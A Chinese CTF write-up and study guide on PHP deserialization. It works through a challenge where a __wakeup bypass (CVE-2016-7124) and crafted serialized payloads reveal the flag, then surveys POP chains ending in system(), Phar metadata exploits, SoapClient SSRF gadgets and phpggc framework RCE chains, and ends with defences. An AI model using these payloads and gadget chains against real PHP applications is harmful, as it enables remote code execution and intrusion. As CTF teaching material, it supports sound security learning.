# PHP 反序列化（对象注入）CTF 解题笔记

> 以工作区题目 `class.php` / `index.php` / `flag.php` 为起点，系统梳理 PHP 反序列化漏洞的识别、审计、利用与常见知识点。
> 适用于 CTF / 靶场 / 真实代码审计。

---

## 目录

1. [漏洞本质](#1-漏洞本质)
2. [题目入口与魔法方法](#2-题目入口与魔法方法)
3. [本题全流程精讲](#3-本题全流程精讲)
4. [POP 链（面向属性编程）](#4-pop-链面向属性编程)
5. [经典利用手法](#5-经典利用手法)
6. [魔法方法速查表](#6-魔法方法速查表)
7. [常用 SPL / 原生类（Gadget）](#7-常用-spl--原生类gadget)
8. [PHP 版本差异](#8-php-版本差异)
9. [找反序列化点的审计方法](#9-找反序列化点的审计方法)
10. [payload 生成脚本](#10-payload-生成脚本)
11. [防御与修复](#11-防御与修复)
12. [做题流程速查卡](#12-做题流程速查卡)

---

## 1. 漏洞本质

**序列化（Serialize）**：把对象/数组/字符串转换成可存储、可传输的字符串（与语言无关的表示）。

```php
class A { public $x = 1; }
$a = new A();
echo serialize($a); // O:1:"A":1:{s:1:"x";i:1;}
```

**反序列化（Unserialize）**：把字符串还原成对象/数组/字符串。

```php
$b = unserialize('O:1:"A":1:{s:1:"x";i:1;}');
```

**漏洞根因**：`unserialize()` 接收的是**用户完全可控的字符串**，而 `unserialize` 会**自动实例化对象并自动触发对象的魔法方法**。如果能控制对象的属性，就能操纵这些魔法方法去执行危险操作（读文件、执行代码、SSRF 等）。

> 一句话：**反序列化本身不是漏洞，漏洞是"反序列化 + 危险魔法方法 + 可控属性"组合出来的。**

序列化字符串格式速记：

| 类型 | 格式 | 示例 |
|---|---|---|
| 字符串 | `s:长度:"内容"` | `s:5:"admin"` |
| 整数 | `i:值` | `i:100` |
| 布尔 | `b:0/1` | `b:1` |
| NULL | `N` | `N` |
| 数组 | `a:个数:{key value ...}` | `a:1:{i:0;s:1:"a";}` |
| 对象 | `O:类名长度:"类名":属性个数:{...}` | `O:4:"Name":2:{...}` |

---

## 2. 题目入口与魔法方法

**入口三要素**（读题先找这三个）：

1. 哪里有 `unserialize()`？
2. 输入可控吗？（`$_GET` / `$_POST` / cookie / 数据库 / 文件）
3. 有没有过滤？

本题目入口（`index.php`）：

```php
$select = $_GET['select'];
$res = unserialize(@$select);
```

`select` 完全可控，**无过滤** → 对象注入成型。

**魔法方法（Magical Methods）**：PHP 在特定事件自动调用的函数，是反序列化最大的元凶。核心记忆口诀：

```
构造销毁 反序列化
wakeup->unserialize 时
destruct->对象销毁时
toString->当字符串用时
invoke->当函数用时
```

---

## 3. 本题全流程精讲

`class.php`：

```php
class Name{
    private $username = 'nonono';
    private $password = 'yesyes';

    public function __construct($username,$password){
        $this->username = $username;
        $this->password = $password;
    }

    function __wakeup(){               // unserialize() 时触发
        $this->username = 'guest';
    }

    function __destruct(){             // 对象销毁时触发
        if ($this->password != 100) { ...die(); }
        if ($this->username === 'admin') {
            global $flag;
            echo $flag;                // 危险 sink
        } else { ...die(); }
    }
}
```

### 3.1 目标是什幺

让 `__destruct` 走到 `echo $flag`：

- `$this->password != 100` 为 **false**（即 password 宽松等于 100）
- `$this->username === 'admin'` 为 **true**（严格等于字符串 `admin`）

### 3.2 构造基础 payload（不绕过的话）

```php
$o = new Name('admin','100');
echo serialize($o);
// O:4:"Name":2:{s:14:"\0Name\0username";s:5:"admin";s:14:"\0Name\0password";s:3:"100";}
```

> **私有属性（private）的 key 必须带类名加两个空字节**：`\0ClassName\0property`。
> 即 `\0Name\0username`，长度按字节算：1(空) + 4(Name) + 1(空) + 8(username) = **14**。
> 用双引号包字符串时 `\0` 会被解析成空字节，务必注意。

> **⚠️ `\0` 与 `%00` 是同一个字节的两种写法（极易混淆，千万别混）**：
> - 空字节就是 0x00。它在**两个场景**里长两种样：
>   - 在 **PHP 双引号字符串** / 脚本源码里 → 写 `"\0"`（或 `"\x00"`），这是**真实的一个字节**。
>   - 在 **URL / HTTP 请求**里 → 必须写 **`%00`**，因为原始空字节塞不进 URL。
> - **结束就一条规矩：进 URL 用 `%00`，进 PHP 双引号串用 `\0`。** 拿到 URL 里照抄 `\0`（反斜杠+0 两个字符）是错的，那是两个普通字符，不是空字节。

> **⚠️ `password` 的类型决定序列化输出（`i:` 还是 `s:`）**：
> - 构造时给**整数**：`new Name('admin', 100)` → 序列化为 `i:100;`
> - 构造时给**字符串**：`new Name('admin', '100')` → 序列化为 `s:3:"100"`
> - **两者都能过 `__destruct` 里的 `!= 100` 宽松比较**。本题实际成功用的是整数 `i:100;`。

### 3.3 干扰：`__wakeup` 覆盖了我们的值

一 `unserialize`，`__wakeup` 立刻把 `username` 改成 `guest`，导致 `=== 'admin'` 失败。**这是本题真正的难点。**

### 3.4 绕过 `__wakeup`（CVE-2016-7124）

把序列化串里**声明的属性个数改得比实际多 1**：`O:4:"Name":2:{...}` → `O:4:"Name":3:{...}`。

因为实际类只有 2 个属性，而串里声明了 3 个，低版本 PHP 会**跳过调用 `__wakeup()`**（CVE-2016-7124，PHP < 5.6.25 / < 7.0.10，且注意 7.4+ 已修复）。

这样 `username` 保持 `admin`，`password` 保持 `"100"`。

### 3.5 最终 payload

**字符串版（password 为 `"100"`）：**

```php
O:4:"Name":3:{s:14:"\0Name\0username";s:5:"admin";s:14:"\0Name\0password";s:3:"100";}
```

**整数版（password 为 `100`，本题实际成功用这个）：**

```php
O:4:"Name":3:{s:14:"\0Name\0username";s:5:"admin";s:14:"\0Name\0password";i:100;}
```

> 两个版本的**唯一区别**是 password：`s:3:"100"`（字符串）vs `i:100;`（整数）。因 `!= 100` 是宽松比较，两者都能直接通过第一个判断。**建议：构造时用你实际想要的类型，序列化出来是什么就用什么，别混。**
>
> 你实际发成功的一条（空字节写成 `%00`，整串直接贴 URL）：
> ```
> ?select=O:4:"Name":3:{s:14:"%00Name%00username";s:5:"admin";s:14:"%00Name%00password";i:100;}
> ```
> 注意：这里 `%00` 直接写在串里、整串放进 URL 也是可以的，只要 PHP 解码后 `s:14` 的长度仍等于实际字节数（空字节算 1 字节）。但**标准做法**是写 `\0` 再整体 `rawurlencode`，让所有特殊字符统一编码，更不易错。

URL 编码后（`%00` 表示空字节，`"` → `%22`，`:` → `%3A`，`{` → `%7B`，`}` → `%7D`，`;` → `%3B`）：

```
?select=O%3A4%3A%22Name%22%3A3%3A%7Bs%3A14%3A%22%00Name%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A14%3A%22%00Name%00password%22%3Bs%3A3%3A%22100%22%3B%7D
```

> 实测请求：
> `http://目标/index.php?select=O%3A4%3A%22Name%22%3A3%3A%7Bs%3A14%3A%22%00Name%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A14%3A%22%00Name%00password%22%3Bs%3A3%3A%22100%22%3B%7D`

### 3.6 流程验证

1. `unserialize` → 属性个数 3 > 实际 2 → **跳过 `__wakeup`** → `username=admin`，`password=100`（整数）或 `"100"`（字符串）
2. 对象销毁 → `__destruct`
3. `100 != 100`（或 `"100" != 100`）→ false（宽松比较相等）→ 不 die
4. `"admin" === 'admin'` → true → `echo $flag` → `Syc{dog_dog_dog_dog}` ✅

---

## 4. POP 链（面向属性编程）

只控制一个对象往往不够，很多漏洞需要**跨多个对象的属性串联触发**，形成一条"利用链"（POP Chain，类比 ROP）。

**POP 链思路**：
- 从**危险 sink**（`eval` / `include` / `file_put_contents` / `system` / `echo $flag`）反向找"谁能调用它"。
- 看这些方法的调用条件，用可控属性去满足。
- 多个魔法方法之间互相调用、层层传递参数。

**经典应用**：

- `__wakeup`/`__destruct` 里调用 `include` → 构造 LFI/RFI
- `__toString` 里访问文件 → 读源码
- `__call`/`__invoke` 里调用 `call_user_func` / `system` → RCE

**独立类间的联动图示**：

```php
class A {
    function __destruct() {
        $this->b->run();   // A 的 destruct 调 B 的方法
    }
}
class B {
    public $cmd;
    function run() { system($this->cmd); }  // 危险 sink
}
// payload: 构造 A->b 指向 B，B->cmd 为系统命令
```

---

## 5. 经典利用手法

### 5.1 属性个数+1 绕过 `__wakeup`（CVE-2016-7124）

```php
O:4:"Name":2:{...}  →  O:4:"Name":3:{...}
```

条件：`unserialize` 后的真实属性数 < 声明数。仅适合低版本 PHP。

### 5.2 私有/受保护属性的空字节 key

- 私有：`\0ClassName\0property`
- 受保护：`\0*\0property`（`\0` + `*` + `\0` + 属性名）

生成时用 PHP 脚本最稳妥，避免手写长度出错。

### 5.3 宽松比较 `==` 绕过

如本题 `!= 100`：传入字符串 `"100"`（`s:3:"100"`）或整数 `100`（`i:100;`）都可通过。`==` 存在强制类型转换，而 `===` 严格，做题要区分。

> **重要**：`serialize` 输出什么类型，取决于你**构造时赋的值**。
> `new Name('admin', 100)` → `i:100;`；`new Name('admin','100')` → `s:3:"100"`。
> 对 `!= 100` 宽松比较，两者等价；但对 `===` 就有区别，做题看清判断用的是 `==` 还是 `===`。

### 5.3.1 类名必须一致（`O:4:"Name"` 里的类名）

序列化串里的类名决定 `unserialize` 生成**哪个类**的对象，从而决定**哪个类的 `__destruct`/`__wakeup` 被触发**：

- `O:4:"Name"` → PHP 找已加载的 `Name` 类 → 实例化 `Name` 对象 → 销毁时触发 `Name::__destruct`（它的 `echo $flag` 才能跑）。
- 类名写错（如 `Admin`）→ PHP 找不到该类 → 生成无方法的 `__PHP_Incomplete_Class`，**没有任何魔法方法**，flag 永远出不来。

同理，**私有属性 key 里的类名也必须是 `Name`**：`\0Name\0username` 才能在 `unserialize` 时绑定到 `Name` 类的私有 `$username`。若写成 `\0username\0password`（漏类名且合拼两个属性），PHP 找不到属于 `Name` 的私有属性，**属性赋不进去**，`$username`/`$password` 保持默认值 `nonono`/`yesyes` → 触发 `NO!!!hacker!!!` 分支。

### 5.4 `__toString` 链（最常见）

对象被当作字符串时触发，常用于把类当路径拼进 `include` / `file_get_contents`。

```php
class Read { public $file;
    function __toString(){ return file_get_contents($this->file); }
}
class X { public $obj;
    function __toString(){ echo $this->obj; }  // 先触发这里，对象被字符串化
}
```

### 5.5 Phar 反序列化

`phar://` 协议的**元数据（meta-data）**在文件被 `file_get_contents` / `include` 等访问时**也会被反序列化**，即使源码里没有 `unserialize()` 调用！常用于配合文件上传。

```php
$phar = new Phar('exp.phar');
$phar->startBuffering();
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$o = new Exploit();
$phar->setMetadata($o);   // 元数据放恶意对象，触发 __destruct / __wakeup
$phar->addFromString('x','x');
$phar->stopBuffering();
// 触发：任意文件操作里用 phar://exp.phar
```

### 5.6 Session 反序列化

PHP 反序列化 session 存储时，若 `session.serialize_handler` 设置不当（如 `php_serialize` 与 `php` 混用），可注入恶意对象。常见场景：`session_start()` 之后的 `$_SESSION`。

### 5.7 Cookie / Base64 包装

很多题目把序列化串 **base64 编码**后再放 cookie，需要先 `base64_decode` 再 `unserialize`。先解码再构造。

### 5.8 数组注入 / 键名绕过

用数组替代对象属性绕过某些 `isset` 判断，或利用 `serialize` 里数组的顺序做处理。

---

## 6. 魔法方法速查表

| 方法 | 触发时机 | 常见利用 |
|---|---|---|
| `__construct()` | `new` 实例化 | 生成初始属性 |
| `__destruct()` | 对象销毁（脚本结束） | 最常用 sink 入口 |
| `__wakeup()` | `unserialize()` 时 | 常用来覆盖属性，需绕过 |
| `__sleep()` | `serialize()` 时 | 决定序列化哪些字段 |
| `__toString()` | 对象被当字符串 | LFI / RCE / 读文件 |
| `__invoke()` | 对象被当函数 | `call_user_func` |
| `__call()` | 调用不存在的方法 | RCE / 拦截 |
| `__callStatic()` | 静态调用不存在的方法 | RCE |
| `__get()` | 访问不存在/不可访问属性 | 数据泄露 |
| `__set()` | 写不存在/不可访问属性 | 覆盖属性 |
| `__isset()` / `__unset()` | isset/unset 不可访问/不存在属性 | 逻辑绕过 |
| `__clone()` | clone 对象 | 复制干扰 |
| `__debugInfo()` | var_dump 对象 | 信息泄露 |

---

## 7. 常用 SPL / 原生类（Gadget）

利用 PHP 内置类的现成方法，无需依赖题目的类，是"无源码题目 / pop 链"神器。

| 内置类 | 用途 | 说明 |
|---|---|---|
| `SoapClient` | SSRF | 反序列化触发 `__call` 发 HTTP 请求，可 CRLF 注入 header |
| `SimpleXMLElement` | XXE | 触发时解析 XML，可外带实体 |
| `SplFileObject` | 读文件 | 读取指定路径 |
| `SplDoublyLinkedList` | 链式调用 | 辅助构造任意方法调用 |
| `Exception` / `Error` | `__toString` | message 内容可控，配合链 |
| `phar` | Phar 反序列化 | 元数据触发 |
| `GdImage` / `FTP` | 特定场景 | 变形 gadget |

> 真实环境常用现成 **Gadget Chain 工具**：如 `phpggc`（自动生成 Laravel/ThinkPHP/Yii/WordPress 等框架的利用链）。

```
phpggc Laravel/RCE1 'system id'
```

---

## 8. PHP 版本差异

| 版本 | 关键点 |
|---|---|
| PHP 5.x | `__wakeup` 绕过（CVE-2016-7124）有效；宽松类型转换宽松 |
| PHP 7.0–7.3 | `__wakeup` 绕过部分仍有效（视小版本） |
| PHP 7.4+ | `__wakeup` 绕过被修复（属性过多会报错），需换其他思路 |
| PHP 8.x | 魔法方法更严格；`==` 类型转换规则变化；部分 gadget 失效 |

> 做题先确认目标 PHP 版本（`phpinfo()` / 报错信息 / 响应头），不同版本利用方式差别很大。

---

## 9. 找反序列化点的审计方法

1. **全局搜索** `unserialize`、`serialize`、`phar://`、`session_start`。
2. **找魔法方法**：`__destruct`、`__wakeup`、`__toString` 等的定义。
3. **追踪输入流**：`$_GET`/`$_POST`/cookie/文件内容是否流入 `unserialize`。
4. **确认过滤**：有没有正则 / 白名单 / 黑名单。
5. **画出调用链**：手动或借助 `phpgcc` / 静态扫描工具（如 `phpstan`、`rips`、`seay`）生成调用图。
6. **确认版本**：影响绕过方式。

---

## 10. payload 生成脚本

用 PHP 本地生成序列化串，避免手写私有属性空字节和长度的错误。

```php
<?php
class Name {
    private $username = 'admin';
    private $password = '100';   // 字符串 → serialize 出 s:3:"100"
    // 注意：不用写 __construct / __destruct / __wakeup，
    //       serialize() 只看类名+私有属性可见性/名字/值，不看魔法方法。
    //       若带 __destruct，脚本结束会触发它去 echo $flag（未定义）而报错。
}
echo serialize(new Name());
// 到手：O:4:"Name":2:{s:14:"\0Name\0username";s:5:"admin";s:14:"\0Name\0password";s:3:"100";}
// 再把 :2: 改成 :3: 绕过 __wakeup
?>
```

> **想要 `i:100;`（整数）？** 把属性改成 `private $password = 100;`（不带引号）即可。

完整生成 + 编码 + 输出 URL 的版本（工作区 `payload_clean.php`）：

```php
<?php
class Name {
    private $username = 'admin';
    private $password = '100';
}
$s = serialize(new Name());                          // :2:
$s = preg_replace('/O:\d+:"Name":\d+:/', 'O:4:"Name":3:', $s);  // 绕 wakeup :3:
echo rawurlencode($s) . "\n";                        // 空字节变 %00
?>
```

在线/命令行生成并编码：

```bash
# 生成 payload（需本地 php）
php -r 'class Name{private $u="admin";private $p="100";} echo serialize(new Name);'
# URL 编码
python3 -c "import urllib.parse;print(urllib.parse.quote('O:4:\"Name\":3:{...}'))"
```

> **铁律**：先 `serialize`，再改属性个数（`:2:→:3:`），**最后** `rawurlencode`。顺序不能乱——编码放最后才能让 `\0` 统一变成 `%00`。最终一定用编码后的 `%00` 版发请求。

---

## 11. 防御与修复

- **不要反序列化不可信数据**：对 `unserialize` 的输入做严格校验。
- `unserialize($data, ['allowed_classes' => false])`：禁止实例化任何类（PHP 7+）。
- 用 `json` 替代 `serialize` 存储用户数据。
- 用白名单校验 `allowed_classes`，只允许安全类。
- 过滤危险输入、开启 `error_reporting`、升级 PHP 到最新版本。
- 对框架 gadget 打补丁、禁用危险函数（`disable_functions`）。

---

## 12. 做题流程速查卡

```
[1] 定位 unserialize 入口
    ↓
[2] 看输入是否可控 & 有无过滤
    ↓
[3] 找魔法方法 & 危险 sink（echo flag / eval / include / system / 文件操作）
    ↓
[4] 明确 sink 触发条件（== 还是 ===）
    ↓
[5] 找干扰逻辑（__wakeup 覆盖等）→ 想绕过
    ↓
[6] 构造序列化 payload（私有属性空字节！属性个数+1 绕 wakeup）
    ↓
[7] 编码（URL / base64）注入
    ↓
[8] 验证 flag / 命令执行结果
```

**核心口诀**：
- 私有属性 key 带 `\0ClassName\0property`（**类名必须对**，否则属性绑不上、`__destruct` 不触发）
- `O:4:"Name"` 里的类名决定生成哪个类的对象 → 触发哪个类的魔法方法
- `__wakeup` 可被属性个数 +1（`:2:→:3:`）绕过（仅低版本 PHP）
- 宽松比较：`"100"`（`s:`）和 `100`（`i:`）都能过 `!= 100`；`===` 则必须严格匹配
- 进 URL 用 `%00`，进 PHP 双引号串用 `\0`（同一个字节两种写法）
- 从 sink 反向推 POP 链
- 无源码用内置类 gadget / `phpggc`

---

> 附：本笔记基于工作区题目
> - `E:\DSH1\index.php`（入口：`$_GET['select']` → `unserialize`）
> - `E:\DSH1\class.php`（`Name` 类，`__wakeup` + `__destruct`）
> - `E:\DSH1\flag.php`（`$flag`）
